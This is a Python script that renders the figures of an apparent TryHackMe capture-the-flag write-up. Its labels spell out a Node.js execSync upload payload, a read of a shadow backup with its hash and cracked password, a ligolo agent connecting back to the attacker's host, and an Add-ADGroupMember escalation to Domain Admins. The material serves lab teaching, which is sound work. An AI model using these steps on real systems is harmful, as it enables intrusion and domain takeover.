"""Generates the figures of this write-up with the Python standard library only.
usage: python make_assets.py
Writes banner.svg, relay.svg, keys.svg, preview-rce.svg, shadow-line.svg, pivot.svg, ace-to-da.svg.
Sizes, field lengths, dates, routes and SIDs are computed here and checked with assert against the values written in
the write-up and visible in the screenshots. Palette: night plum with violet, teal, pink and a signal yellow."""
import html
import ipaddress
import datetime
import os

HERE = os.path.dirname(os.path.abspath(__file__))
SANS = "'Segoe UI','Helvetica Neue',Arial,sans-serif"
MONO = "Consolas,'SFMono-Regular','Courier New',monospace"
BG1, BG2 = '#120a1f', '#26103c'
INK, MUTE, DIM = '#f4eefc', '#b9a8d6', '#6f5c92'
VIOLET, TEAL, PINK, YELLOW, RED, GREEN = '#a78bfa', '#2dd4bf', '#ff5fa2', '#ffd166', '#ff4d6d', '#5eea8a'
CARD, DARK = '#1a0f2c', '#0d0718'
MK = {VIOLET: 'vi', TEAL: 'te', PINK: 'pk', YELLOW: 'yl', RED: 'rd', GREEN: 'gr'}

# ---- facts written in the write-up and visible in the screenshots, checked here
SHADOW_USER = 'svc-drop'
SHADOW_SALT = 'f1331af25300c7f3'
SHADOW_HASH = '7twueSf8eUyvgYnPWElPYpspGgBuYJ.TMGrPZ2OBC6pGq18ZGkkPke9S0tRlQ3EpiRLWEqhgnqkh2BOHfdCCH0'
SHADOW_TAIL = ':19700:0:99999:7:::'
SHADOW_LINE = '%s:$6$%s$%s%s' % (SHADOW_USER, SHADOW_SALT, SHADOW_HASH, SHADOW_TAIL)
assert len(SHADOW_SALT) == 16 and len(SHADOW_HASH) == 86          # SHA-512 crypt: 16-char salt, 86-char hash
assert len(SHADOW_LINE) + 1 == 135                                # ls: shadow.bak is 135 bytes (line plus newline)
CHANGED = datetime.date(1970, 1, 1) + datetime.timedelta(days=19700)
JOHN_S, JOHN_RATE = 4 * 60 + 27, 1160                             # 0:00:04:27 DONE, 1160c/s
JOHN_GUESSES = JOHN_S * JOHN_RATE
assert 309000 < JOHN_GUESSES < 310000
assert 6392031 // 1024 == 6242                                    # ls: 6392031 bytes, scp: 6242KB
FLAG = 'THM{d34d_dr0p_d0m41n_pwn3d}'
SID_DA, SID_IT = 'S-1-5-21-2304234032-2319324522-87291130-512', 'S-1-5-21-2304234032-2319324522-87291130-1104'
assert SID_DA.rsplit('-', 1)[1] == '512' and SID_IT.rsplit('-', 1)[1] == '1104'   # whoami /groups
ROUTES = [('192.168.11.0/24', 'ligolo'), ('192.168.11.200/32', 'tun0')]


def route_for(addr):
    a = ipaddress.ip_address(addr)
    best = max((ipaddress.ip_network(n) for n, _ in ROUTES if a in ipaddress.ip_network(n)), key=lambda n: n.prefixlen)
    return best, dict(ROUTES)[str(best)]


assert route_for('192.168.11.200')[1] == 'tun0' and route_for('192.168.11.100')[1] == 'ligolo' and route_for('192.168.11.51')[1] == 'ligolo'


def esc(s):
    return html.escape(str(s), quote=False)


def T(x, y, s, size=14, fill=INK, weight='normal', anchor='start', fam=SANS, op=1):
    return ('<text x="%.1f" y="%.1f" font-family="%s" font-size="%s" font-weight="%s" fill="%s" fill-opacity="%s" '
            'text-anchor="%s">%s</text>') % (x, y, fam, size, weight, fill, op, anchor, esc(s))


def M(x, y, s, size=12, fill=INK, weight='normal', anchor='start', op=1):
    return T(x, y, s, size, fill, weight, anchor, MONO, op)


def R(x, y, w, h, fill='none', stroke=None, sw=1.2, rx=10, op=1, extra=''):
    st = ' stroke="%s" stroke-width="%s"' % (stroke, sw) if stroke else ''
    return '<rect x="%.1f" y="%.1f" width="%.1f" height="%.1f" rx="%s" fill="%s" fill-opacity="%s"%s %s/>' % (x, y, w, h, rx, fill, op, st, extra)


def L(x1, y1, x2, y2, stroke, sw=1.5, dash=None, op=1, extra=''):
    d = ' stroke-dasharray="%s"' % dash if dash else ''
    return '<line x1="%.1f" y1="%.1f" x2="%.1f" y2="%.1f" stroke="%s" stroke-width="%s" stroke-opacity="%s"%s stroke-linecap="round" %s/>' % (x1, y1, x2, y2, stroke, sw, op, d, extra)


def P(d, fill='none', stroke=None, sw=1.5, op=1, extra='', anim=''):
    st = ' stroke="%s" stroke-width="%s"' % (stroke, sw) if stroke else ''
    return '<path d="%s" fill="%s" fill-opacity="%s"%s stroke-linecap="round" stroke-linejoin="round" %s>%s</path>' % (d, fill, op, st, extra, anim)


def C(cx, cy, r, fill='none', stroke=None, sw=1.2, op=1):
    st = ' stroke="%s" stroke-width="%s"' % (stroke, sw) if stroke else ''
    return '<circle cx="%.1f" cy="%.1f" r="%.1f" fill="%s" fill-opacity="%s"%s/>' % (cx, cy, r, fill, op, st)


def pill(x, y, w, h, label, color, tc=BG1, size=12):
    return R(x, y, w, h, color, None, 0, h / 2) + M(x + w / 2, y + h / 2 + size * 0.36, label, size, tc, 'bold', 'middle')


def flow(dur='1.4s'):
    return '<animate attributeName="stroke-dashoffset" from="0" to="-26" dur="%s" repeatCount="indefinite"/>' % dur


def marker(i, color):
    return ('<marker id="%s" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">'
            '<path d="M0,0 L10,5 L0,10 z" fill="%s"/></marker>') % (i, color)


def svg(w, h, body, title):
    marks = '\n'.join(marker(MK[c], c) for c in MK) + '\n' + marker('mu', MUTE)
    return ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 %d %d" width="%d" height="%d" role="img" aria-label="%s">\n'
            '<defs>\n<linearGradient id="bg" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="%s"/><stop offset="1" stop-color="%s"/></linearGradient>\n'
            '<radialGradient id="glow"><stop offset="0" stop-color="%s" stop-opacity="0.55"/><stop offset="1" stop-color="%s" stop-opacity="0"/></radialGradient>\n'
            '<pattern id="dots" width="28" height="28" patternUnits="userSpaceOnUse"><circle cx="2" cy="2" r="1.2" fill="#ffffff" fill-opacity="0.06"/></pattern>\n'
            '<pattern id="hatch" width="8" height="8" patternUnits="userSpaceOnUse" patternTransform="rotate(45)"><rect width="8" height="8" fill="%s" fill-opacity="0.10"/><line x1="0" y1="0" x2="0" y2="8" stroke="%s" stroke-width="3" stroke-opacity="0.45"/></pattern>\n'
            '<clipPath id="all"><rect width="%d" height="%d" rx="18"/></clipPath>\n%s\n</defs>\n'
            '<g clip-path="url(#all)">\n<rect width="%d" height="%d" fill="url(#bg)"/><rect width="%d" height="%d" fill="url(#dots)"/>\n%s\n</g>\n</svg>\n') % (
        w, h, w, h, esc(title), BG1, BG2, YELLOW, YELLOW, DIM, DIM, w, h, marks, w, h, w, h, body)


def save(name, w, h, body, title):
    with open(os.path.join(HERE, name), 'w', encoding='utf-8', newline='\n') as f:
        f.write(svg(w, h, ''.join(body) if isinstance(body, list) else body, title))


def key_icon(cx, cy, col, scale=1.0):
    s = scale
    g = [C(cx, cy, 15 * s, 'none', col, 3.2), C(cx, cy, 5 * s, col)]
    g.append(L(cx + 15 * s, cy, cx + 84 * s, cy, col, 3.6))
    g.append(L(cx + 62 * s, cy, cx + 62 * s, cy + 14 * s, col, 3.6))
    g.append(L(cx + 78 * s, cy, cx + 78 * s, cy + 11 * s, col, 3.6))
    return ''.join(g)


# ================================================================ banner: the loose brick
def banner():
    W, H = 1200, 440
    b = []
    b.append(T(60, 150, 'DEAD', 66, INK, '800'))
    b.append(T(60, 218, 'DROP', 66, VIOLET, '800'))
    b.append(T(62, 262, 'TRYHACKME  /  JR PENTESTER CHALLENGES  /  DMZ TO DOMAIN CONTROLLER', 13, INK, 'bold'))
    b.append(T(62, 288, 'A loose brick, a hidden APK, a tunnel and one AddMember right', 14.5, MUTE))
    b.append(pill(60, 314, 112, 30, '28 SHOTS', VIOLET, BG1, 12))
    b.append(pill(182, 314, 118, 30, '5 ANSWERS', PINK, BG1, 12))
    b.append(pill(310, 314, 86, 30, '1 FLAG', YELLOW, BG1, 12))
    b.append(M(62, 412, 'exploitcartel', 13, DIM, 'bold'))
    # the wall
    wx, wy = 570, 50
    b.append(R(wx - 12, wy - 12, 580, 340, DARK, '#3a2460', 3, 18))
    bw, bh, gap = 128, 46, 6
    pulled = (2, 2)
    for r in range(6):
        y = wy + r * (bh + gap)
        if r % 2 == 0:
            cells = [(wx + c * (bw + gap), bw) for c in range(4)]
        else:
            cells = [(wx, 61)] + [(wx + 67 + c * (bw + gap), bw) for c in range(3)] + [(wx + 67 + 3 * (bw + gap), 67)]
        for c, (x, w) in enumerate(cells):
            if (r, c) == pulled:
                b.append(R(x, y, w, bh, '#05030a', None, 0, 5))
                continue
            shade = ('#2c1a4d', '#33205a', '#26163f')[(r * 5 + c * 3) % 3]
            b.append(R(x, y, w, bh, shade, '#46307a', 1, 5))
    px, py = wx + pulled[1] * (bw + gap), wy + pulled[0] * (bh + gap)
    b.append(C(px + 64, py + 24, 100, 'url(#glow)', None, 0, 0.7))
    # the envelope coming out of the hole
    b.append(R(px + 12, py + 6, 104, 36, '#f4eefc', None, 0, 4))
    b.append(P('M %d,%d L %d,%d L %d,%d' % (px + 12, py + 6, px + 64, py + 28, px + 116, py + 6), 'none', VIOLET, 2.2))
    b.append(M(px + 64, py + 58, 'shadow.bak', 11, YELLOW, 'bold', 'middle'))
    # the loose brick, half pulled out
    b.append(R(px + 84, py - 30, bw, bh, '#000', None, 0, 5, 0.45))
    b.append(R(px + 78, py - 36, bw, bh, '#4a2f86', '#8b6ff0', 1.6, 5))
    # chalk mark
    b.append(P('M %d,%d l 14,14 M %d,%d l -14,14' % (wx + 360, wy + 12, wx + 374, wy + 12), 'none', YELLOW, 3))
    b.append(M(wx + 268, wy + 338, '/opt/app/backup/shadow.bak  -  135 bytes, one line', 12, MUTE, 'normal', 'middle'))
    save('banner.svg', W, H, b, 'A brick wall with one brick pulled out and an envelope inside the hole')


# ================================================================ relay: five questions, five hand-offs
def relay():
    W, H = 1000, 560
    b = [T(40, 50, 'FIVE QUESTIONS, FIVE HAND-OFFS', 22, INK, '800'),
         T(40, 74, 'each answer opened the next stage, and each came from a different place', 13, MUTE)]
    cards = [('Q1', 'SSH PASSWORD', ['dropsofjupiter'], 'shadow.bak + john', TEAL),
             ('Q2', 'APP CREDENTIALS', ['j.harris:', 'DropsOfJupiter2026!'], 'APK opened in jadx', TEAL),
             ('Q3', 'AD RIGHT', ['AddMember'], 'BloodHound + ACL query', VIOLET),
             ('Q4', 'TARGET GROUP', ['ITSupport-Admins'], 'group nesting', VIOLET),
             ('Q5', 'THE FLAG', [FLAG[:14], FLAG[14:]], 'Administrator desktop', YELLOW)]
    cw, gap, x0, y0 = 164, 25, 40, 120
    for i, (q, title, vals, how, col) in enumerate(cards):
        x = x0 + i * (cw + gap)
        b.append(R(x, y0, cw, 250, CARD, col, 1.8, 16))
        b.append(R(x, y0, cw, 250, col, None, 0, 16, 0.06))
        b.append(pill(x + 14, y0 + 16, 44, 24, q, col, BG1, 12))
        b.append(T(x + 14, y0 + 68, title, 13, col, 'bold'))
        b.append(R(x + 12, y0 + 84, cw - 24, 74, DARK, None, 0, 10))
        for j, v in enumerate(vals):
            b.append(M(x + cw / 2, y0 + (126 if len(vals) == 1 else 112 + j * 22), v, 11.5 if len(vals) > 1 else 12.5, INK, 'bold', 'middle'))
        b.append(L(x + 14, y0 + 180, x + cw - 14, y0 + 180, DIM, 1, '3 3', 0.8))
        b.append(M(x + 14, y0 + 204, 'found with', 10, DIM, 'bold'))
        b.append(T(x + 14, y0 + 226, how, 12, MUTE))
        if i < 4:
            b.append(L(x + cw + 3, y0 + 125, x + cw + gap - 3, y0 + 125, MUTE, 2, None, 1, 'marker-end="url(#mu)"'))
    # zones
    zones = [(0, 1, 'WEB SERVER  192.168.11.200', TEAL), (2, 3, 'ACTIVE DIRECTORY  deaddrop.loc', VIOLET), (4, 4, 'DOMAIN CONTROLLER', YELLOW)]
    for a, z, label, col in zones:
        xa, xz = x0 + a * (cw + gap), x0 + z * (cw + gap) + cw
        b.append(L(xa, 396, xz, 396, col, 3))
        b.append(L(xa, 396, xa, 388, col, 3)); b.append(L(xz, 396, xz, 388, col, 3))
        b.append(M((xa + xz) / 2, 420, label, 11.5, col, 'bold', 'middle'))
    b.append(R(40, 456, 920, 70, CARD, DIM, 1.4, 14))
    b.append(T(60, 484, 'The web server gave the first two answers. Q2 was the pivot: a username and password for the domain,', 13, INK))
    b.append(T(60, 506, 'hard-coded in an Android app that sat on the server, which turned a web foothold into an AD account.', 13, MUTE))
    save('relay.svg', W, H, b, 'Five questions and the five answers, each opened by the one before and grouped by the machine it came from')


# ================================================================ keys: three keys, one lock
def keys():
    W, H = 1000, 600
    b = [T(40, 50, 'THREE KEYS, ONE LOCK', 22, INK, '800'),
         T(40, 74, 'the database gave two passwords that open nothing: the real key was hidden in a backup file', 13, MUTE)]
    keyrows = [('admin', 'SuperSecretAdm1n!', 'SQL injection, UNION dump of users', RED, False),
               ('svc-backup', 'BackupAgent2024', 'SQL injection, UNION dump of users', RED, False),
               ('svc-drop', 'dropsofjupiter', 'shadow.bak, cracked with john', GREEN, True)]
    lx, ly = 740, 330
    for i, (user, pw, src, col, ok) in enumerate(keyrows):
        y = 130 + i * 130
        b.append(R(40, y, 470, 100, CARD, col, 1.8, 14))
        b.append(key_icon(76, y + 50, col, 0.9))
        b.append(M(180, y + 34, user, 15, INK, 'bold'))
        b.append(M(180, y + 58, pw, 13, col, 'bold'))
        b.append(M(180, y + 82, src, 10.5, MUTE))
        ex = 640 if not ok else lx - 78
        b.append(L(512, y + 50, ex, y + 50, col, 2.4, '7 6', 1, 'marker-end="url(#%s)"' % MK[col] if ok else ''))
        if not ok:
            b.append(L(ex + 2, y + 50, ex + 28, y + 24, col, 3, None, 1))
            b.append(L(ex + 2, y + 50, ex + 28, y + 76, col, 3, None, 1))
            b.append(L(ex - 14, y + 36, ex - 2, y + 50, col, 3)); b.append(L(ex - 14, y + 64, ex - 2, y + 50, col, 3))
            b.append(M(ex - 6, y + 98, 'refused', 11, col, 'bold', 'middle'))
        else:
            b.append(M(620, y + 98, 'accepted', 11, GREEN, 'bold', 'middle'))
    # the lock
    b.append(R(lx - 70, ly - 78, 280, 232, CARD, VIOLET, 2, 16))
    b.append(P('M %d,%d v -28 a 36,36 0 0 1 72,0 v 28' % (lx + 0, ly - 36), 'none', VIOLET, 8))
    b.append(R(lx - 22, ly - 36, 140, 100, VIOLET, None, 0, 14))
    b.append(C(lx + 48, ly + 8, 11, BG1)); b.append(R(lx + 44, ly + 12, 8, 26, BG1, None, 0, 3))
    b.append(M(lx + 70, ly + 100, 'SSH  port 22', 13, INK, 'bold', 'middle'))
    b.append(M(lx + 70, ly + 122, '192.168.11.200', 12, MUTE, 'normal', 'middle'))
    b.append(L(40, 540, 960, 540, DIM, 1, '4 4', 0.7))
    b.append(T(40, 566, 'The room hint pointed at web artifacts and gobuster, which also failed: the hash was reached through code execution,', 12, MUTE))
    b.append(T(40, 584, 'not through a directory listing. Both dumped passwords were decoys, and the new account svc-drop appeared only in shadow.bak.', 12, MUTE))
    save('keys.svg', W, H, b, 'Three credentials tried against SSH: two from the database are refused and the one cracked from shadow.bak is accepted')


# ================================================================ preview: the file that gets run
def preview_rce():
    W, H = 1000, 660
    b = [T(40, 50, 'A PREVIEW THAT RUNS THE FILE', 22, INK, '800'),
         T(40, 74, 'GET /preview/:filename calls require() on every .js upload, so the upload is the program', 13, MUTE)]
    # the routes
    routes = [('GET/POST /login', DIM), ('GET /dashboard', DIM), ('POST /upload', PINK), ('GET /preview/:filename', PINK), ('POST /rename', DIM), ('POST /delete', DIM)]
    x = 40
    for label, col in routes:
        w = len(label) * 7.4 + 22
        b.append(R(x, 96, w, 28, DARK, col, 1.6, 14))
        b.append(M(x + w / 2, 115, label, 11.5, INK if col != DIM else MUTE, 'bold' if col != DIM else 'normal', 'middle'))
        x += w + 10
    # the pipeline
    steps = [('1', 'POST /upload', 'multipart field  file,  a name that ends in .js', PINK),
             ('2', 'GET /preview/x.js', 'requireAuth passes, the extension is .js', PINK),
             ('3', 'require(filePath)', 'runs the file inside the Node.js server', RED),
             ('4', 'the page prints the result', 'whatever module.exports evaluates to', GREEN)]
    for i, (n, title, sub, col) in enumerate(steps):
        y = 156 + i * 108
        b.append(R(40, y, 430, 84, CARD, col, 1.8, 14))
        b.append(C(76, y + 42, 18, col)); b.append(M(76, y + 48, n, 16, BG1, 'bold', 'middle'))
        b.append(M(112, y + 36, title, 14, INK, 'bold'))
        b.append(T(112, y + 60, sub, 12, MUTE))
        if i < 3:
            b.append(L(76, y + 86, 76, y + 106, MUTE, 2, None, 1, 'marker-end="url(#mu)"'))
    # the payload
    b.append(R(500, 156, 460, 392, DARK, '#3a2460', 2, 14))
    b.append(R(500, 156, 460, 28, '#1f1236', None, 0, 14)); b.append(R(500, 170, 460, 14, '#1f1236', None, 0, 0))
    for i, c in enumerate((RED, YELLOW, GREEN)):
        b.append(C(520 + i * 18, 170, 5, c))
    b.append(M(600, 174, 'the uploaded file', 11, MUTE))
    code = [("const {execSync} = require('child_process');", INK),
            ("module.exports = execSync(", INK),
            ("  'id; hostname; ls -la /opt/app'", YELLOW),
            (").toString();", INK)]
    for j, (ln, col) in enumerate(code):
        b.append(M(520, 214 + j * 22, ln, 12, col))
    b.append(L(520, 318, 940, 318, DIM, 1, '4 4', 0.8))
    b.append(M(520, 342, 'what the page returned', 11, MUTE, 'bold'))
    b.append(R(512, 354, 436, 76, GREEN, None, 0, 8, 0.12))
    b.append(M(524, 380, 'uid=996(node) gid=996(node) groups=996(node)', 12, GREEN, 'bold'))
    b.append(M(524, 404, 'tryhackme-2404', 12, GREEN, 'bold'))
    b.append(M(520, 458, 'the same trick read the backup folder:', 11, MUTE))
    b.append(M(520, 480, "cat /opt/app/backup/shadow.bak", 12, YELLOW))
    b.append(L(520, 500, 940, 500, DIM, 1, '4 4', 0.8))
    b.append(M(520, 524, 'service account: node, uid 996, not root', 11.5, MUTE))
    b.append(R(40, 596, 920, 44, CARD, DIM, 1.4, 12))
    b.append(M(60, 624, 'a preview should read a file and show it as text. Here the same line of code also executes it, with the rights of the server.', 11.5, INK))
    save('preview-rce.svg', W, H, b, 'The upload and preview routes, with require() running an uploaded file and returning the id output')


# ================================================================ shadow line: anatomy
def shadow_line():
    W, H = 1000, 640
    b = [T(40, 50, 'ANATOMY OF A 135-BYTE FILE', 22, INK, '800'),
         T(40, 74, '/opt/app/backup/shadow.bak holds one line, drawn here with every field to scale', 13, MUTE)]
    s, x0, y0, h = 6.7, 50.0, 118, 54
    segs = [(SHADOW_USER, VIOLET, 'user'), (':', DIM, ''), ('$6$', TEAL, 'algo'), (SHADOW_SALT, YELLOW, 'salt'), ('$', DIM, ''),
            (SHADOW_HASH, PINK, 'hash'), (SHADOW_TAIL, DIM, 'aging')]
    centers = {}
    x = x0
    for text, col, key in segs:
        w = len(text) * s
        b.append(R(x, y0, w - 1.2, h, col, None, 0, 4, 0.9 if col != DIM else 0.35))
        if key == 'hash':
            b.append(M(x + w / 2, y0 + 33, text[:10] + ' ...  86 characters ...  ' + text[-6:], 11, BG1, 'bold', 'middle'))
        elif key:
            b.append(M(x + w / 2, y0 + 33, text, 9.8 if key == 'aging' else 9 if key == 'algo' else 10.5, BG1 if col != DIM else MUTE, 'bold', 'middle'))
        else:
            b.append(M(x + w / 2, y0 + 33, text, 11, MUTE, 'bold', 'middle'))
        if key:
            centers[key] = x + w / 2
        x += w
    b.append(M(x0, y0 - 10, '134 characters + the newline = 135 bytes, the size ls reported', 11, MUTE))
    boxes = [('user', VIOLET, 'ACCOUNT', ['svc-drop: a user that', 'nobody had seen yet']),
             ('algo', TEAL, 'ALGORITHM', ['$6$ means SHA-512', 'crypt, a slow hash']),
             ('salt', YELLOW, 'SALT', ['16 characters, so two', 'equal passwords differ']),
             ('hash', PINK, 'HASH', ['86 characters: the', 'target of john']),
             ('aging', DIM, 'PASSWORD AGING', ['changed on day 19700', '= %s' % CHANGED.isoformat(), 'min 0, max 99999, warn 7'])]
    bx = [40, 232, 424, 616, 808]
    for (key, col, title, lines), x in zip(boxes, bx):
        by = 232
        b.append(L(centers[key], y0 + h + 2, x + 88, by - 2, col if col != DIM else MUTE, 1.4, '4 4', 0.9))
        b.append(R(x, by, 176, 118, CARD, col if col != DIM else MUTE, 1.6, 12))
        b.append(M(x + 14, by + 26, title, 11.5, col if col != DIM else MUTE, 'bold'))
        for j, ln in enumerate(lines):
            b.append(T(x + 14, by + 52 + j * 20, ln, 12, INK if j == 0 else MUTE))
    # john
    b.append(T(40, 398, 'WHAT JOHN DID WITH IT', 15, INK, 'bold'))
    stats = [('5000', 'iterations per guess', 'sha512crypt, cost 1 in the output', TEAL),
             ('1,160', 'guesses per second', 'on 2 OpenMP threads', YELLOW),
             ('4 min 27 s', 'until it stopped', '0:00:04:27 in the DONE line', PINK),
             ('~310,000', 'guesses in that time', 'computed: %d s x %d per second' % (JOHN_S, JOHN_RATE), VIOLET)]
    for i, (big, lab, sub, col) in enumerate(stats):
        x = 40 + i * 232
        b.append(R(x, 416, 216, 112, CARD, col, 1.6, 12))
        b.append(T(x + 16, 462, big, 28, col, '800'))
        b.append(T(x + 16, 486, lab, 13, INK, 'bold'))
        b.append(M(x + 16, 508, sub, 10, MUTE))
    b.append(R(40, 548, 920, 56, CARD, GREEN, 1.6, 12))
    b.append(M(60, 572, 'dropsofjupiter    (svc-drop)', 14, GREEN, 'bold'))
    b.append(T(60, 592, 'a password that sits on a common wordlist: a slow hash only buys time, it does not fix a weak password', 12, MUTE))
    save('shadow-line.svg', W, H, b, 'The shadow line split into user, algorithm, salt, hash and aging fields drawn to scale, with the numbers of the john run')


# ================================================================ pivot
def pivot():
    W, H = 1000, 700
    b = [T(40, 50, 'A TUNNEL THROUGH THE WEB SERVER', 22, INK, '800'),
         T(40, 74, 'the agent calls out to the attacker, and a route sends the internal network back through that call', 13, MUTE)]
    zx = [(40, 250, 'ATTACKBOX', VIOLET), (380, 240, 'WEB SERVER  (DMZ)', TEAL), (710, 250, 'INTERNAL  192.168.11.0/24', YELLOW)]
    for x, w, title, col in zx:
        b.append(R(x, 104, w, 330, CARD, col, 1.8, 16))
        b.append(R(x, 104, w, 330, col, None, 0, 16, 0.05))
        b.append(M(x + 14, 130, title, 12, col, 'bold'))
    # attackbox
    b.append(R(56, 150, 218, 62, DARK, None, 0, 10)); b.append(M(70, 174, 'ligolo-proxy -selfcert', 11.5, INK, 'bold')); b.append(M(70, 196, 'listening on 0.0.0.0:11601', 11, MUTE))
    b.append(R(56, 226, 218, 52, DARK, None, 0, 10)); b.append(M(70, 250, 'tun0  192.168.21.18', 11.5, INK, 'bold')); b.append(M(70, 268, 'the VPN side', 10.5, MUTE))
    b.append(R(56, 292, 218, 52, DARK, VIOLET, 1.4, 10)); b.append(M(70, 316, 'ligolo  (new tun)', 11.5, VIOLET, 'bold')); b.append(M(70, 334, 'ip tuntap add ... mode tun', 10.5, MUTE))
    # web server
    b.append(R(396, 150, 208, 62, DARK, None, 0, 10)); b.append(M(410, 174, 'svc-drop@tryhackme-2404', 11, INK, 'bold')); b.append(M(410, 196, '192.168.11.200', 11, MUTE))
    b.append(R(396, 226, 208, 92, DARK, TEAL, 1.4, 10))
    b.append(M(410, 250, '/tmp/agent', 12, TEAL, 'bold'))
    b.append(M(410, 270, '-connect 192.168.21.18:11601', 10, INK)); b.append(M(410, 288, '-ignore-cert', 10, INK)); b.append(M(410, 306, 'session 02ffff550af3', 10, MUTE))
    # internal
    b.append(R(726, 150, 218, 70, DARK, YELLOW, 1.4, 10)); b.append(M(740, 176, 'DEADDROP-DC', 13, YELLOW, 'bold')); b.append(M(740, 198, '192.168.11.100', 11.5, INK))
    b.append(R(726, 234, 218, 70, DARK, None, 0, 10)); b.append(M(740, 260, 'DEADDROP-WRK', 13, INK, 'bold')); b.append(M(740, 282, '192.168.11.51', 11.5, MUTE))
    b.append(M(726, 332, 'reachable only from the web server', 11, MUTE))
    # arrows: ssh, reverse connect
    b.append(L(274, 190, 396, 190, TEAL, 2.4, None, 1, 'marker-end="url(#te)"'))
    b.append(M(335, 180, 'ssh :22', 10.5, TEAL, 'bold', 'middle'))
    b.append(L(396, 258, 274, 258, PINK, 2.4, '7 6', 1, 'marker-end="url(#pk)"'))
    b.append(M(335, 247, 'agent calls out', 10.5, PINK, 'bold', 'middle'))
    # the tunnel pipe
    b.append(R(274, 372, 452, 30, '#0d3b36', TEAL, 2, 15))
    b.append('<line x1="286" y1="387" x2="714" y2="387" stroke="%s" stroke-width="3" stroke-dasharray="10 8" stroke-linecap="round">%s</line>' % (TEAL, flow('1.2s')))
    b.append(M(500, 420, 'ligolo tunnel: ip route add 192.168.11.0/24 dev ligolo', 11, TEAL, 'bold', 'middle'))
    b.append(L(165, 344, 165, 372, VIOLET, 2.4)); b.append(L(165, 387, 274, 387, VIOLET, 2.4))
    b.append(L(726, 387, 835, 387, YELLOW, 2.4)); b.append(L(835, 387, 835, 306, YELLOW, 2.4, None, 1, 'marker-end="url(#yl)"'))
    # route table
    b.append(T(40, 478, 'WHICH ROUTE WINS  (the longest prefix)', 14, INK, 'bold'))
    b.append(M(40, 500, 'ip route add 192.168.11.0/24 dev ligolo        ip route add 192.168.11.200/32 dev tun0', 11, MUTE))
    heads = [('DESTINATION', 40), ('MATCHES', 220), ('LEAVES THROUGH', 560), ('WHY', 760)]
    for t, x in heads:
        b.append(M(x, 532, t, 10, DIM, 'bold'))
    rows = [('192.168.11.200', 'the web server', 'host'), ('192.168.11.100', 'DEADDROP-DC', 'net'), ('192.168.11.51', 'DEADDROP-WRK', 'net')]
    for i, (addr, name, kind) in enumerate(rows):
        y = 548 + i * 40
        net, dev = route_for(addr)
        col = TEAL if dev == 'tun0' else YELLOW
        b.append(R(32, y - 6, 936, 34, col, None, 0, 8, 0.08))
        b.append(M(40, y + 16, addr, 12.5, INK, 'bold'))
        b.append(M(220, y + 16, '%s  (%s)' % (net, name), 11.5, MUTE))
        b.append(pill(560, y + 1, 110, 22, dev, col, BG1, 11))
        b.append(M(760, y + 16, 'the /32 is more specific' if dev == 'tun0' else 'only the /24 covers it', 11, MUTE))
    save('pivot.svg', W, H, b, 'Three zones: the attackbox, the web server running the ligolo agent, and the internal network behind it, with the route table')


# ================================================================ ace to domain admins
def ace_to_da():
    W, H = 1000, 600
    b = [T(40, 50, 'FROM ONE ACE TO DOMAIN ADMINS', 22, INK, '800'),
         T(40, 74, 'a write permission on the member attribute is the right that BloodHound draws as AddMember', 13, MUTE)]
    cw, gap, x0, y0 = 214, 26, 40, 112
    cols = [VIOLET, PINK, TEAL, YELLOW]
    heads = ['THE ACE', 'WHAT IT MEANS', 'THE GROUP', 'THE PRIZE']
    bodies = [['ActiveDirectoryRights:', '  WriteProperty', 'ObjectType:', '  bf9679c0-0de6-11d0-', '  a285-00aa003049e2', 'Allow  /  IsInherited False', 'DEADDROP\\j.harris'],
              ['that GUID is the', '"member" attribute', '', 'WriteProperty on it', '= write the member list', '= AddMember', '(Q3)'],
              ['ITSupport-Admins', 'RID %s' % SID_IT.rsplit('-', 1)[1], '', 'a custom group, so', 'its RID is above 1000', '', '(Q4)'],
              ['Domain Admins', 'RID %s' % SID_DA.rsplit('-', 1)[1], '', 'ITSupport-Admins is', 'nested inside it', '', 'so its members are DA']]
    for i in range(4):
        x = x0 + i * (cw + gap)
        col = cols[i]
        b.append(R(x, y0, cw, 258, CARD, col, 1.8, 16))
        b.append(R(x, y0, cw, 258, col, None, 0, 16, 0.06))
        b.append(M(x + 14, y0 + 28, heads[i], 12, col, 'bold'))
        for j, ln in enumerate(bodies[i]):
            colr = INK if (i == 0 and j in (1, 3, 4, 6)) or (i != 0 and j in (0, 1)) else MUTE
            if i == 1 and j in (4, 5):
                colr = PINK
            b.append(M(x + 14, y0 + 58 + j * 26, ln, 11.5, colr, 'bold' if colr in (INK, PINK) else 'normal'))
        if i < 3:
            b.append(L(x + cw + 3, y0 + 129, x + cw + gap - 3, y0 + 129, MUTE, 2, None, 1, 'marker-end="url(#mu)"'))
    # commands
    b.append(T(40, 408, 'WHAT THE ESCALATION ITSELF LOOKS LIKE', 14, INK, 'bold'))
    steps = [('1', 'Add-ADGroupMember -Identity "ITSupport-Admins" -Members "j.harris"', VIOLET),
             ('2', 'a fresh logon or ticket, so the new group shows up in the token', TEAL),
             ('3', 'type C:\\Users\\Administrator\\Desktop\\flag.txt  ->  ' + FLAG, YELLOW)]
    for i, (n, text, col) in enumerate(steps):
        y = 424 + i * 46
        b.append(R(40, y, 920, 36, CARD, col, 1.4, 10))
        b.append(C(64, y + 18, 11, col)); b.append(M(64, y + 23, n, 12, BG1, 'bold', 'middle'))
        b.append(M(88, y + 23, text, 11.5, INK))
    b.append(M(40, 582, 'on this shared instance another player had already done step 1, so whoami /groups already listed both groups', 10.5, DIM))
    save('ace-to-da.svg', W, H, b, 'An access control entry that allows writing the member attribute, the AddMember right, the ITSupport-Admins group and Domain Admins')


if __name__ == '__main__':
    banner()
    relay()
    keys()
    preview_rce()
    shadow_line()
    pivot()
    ace_to_da()
    print('ok')
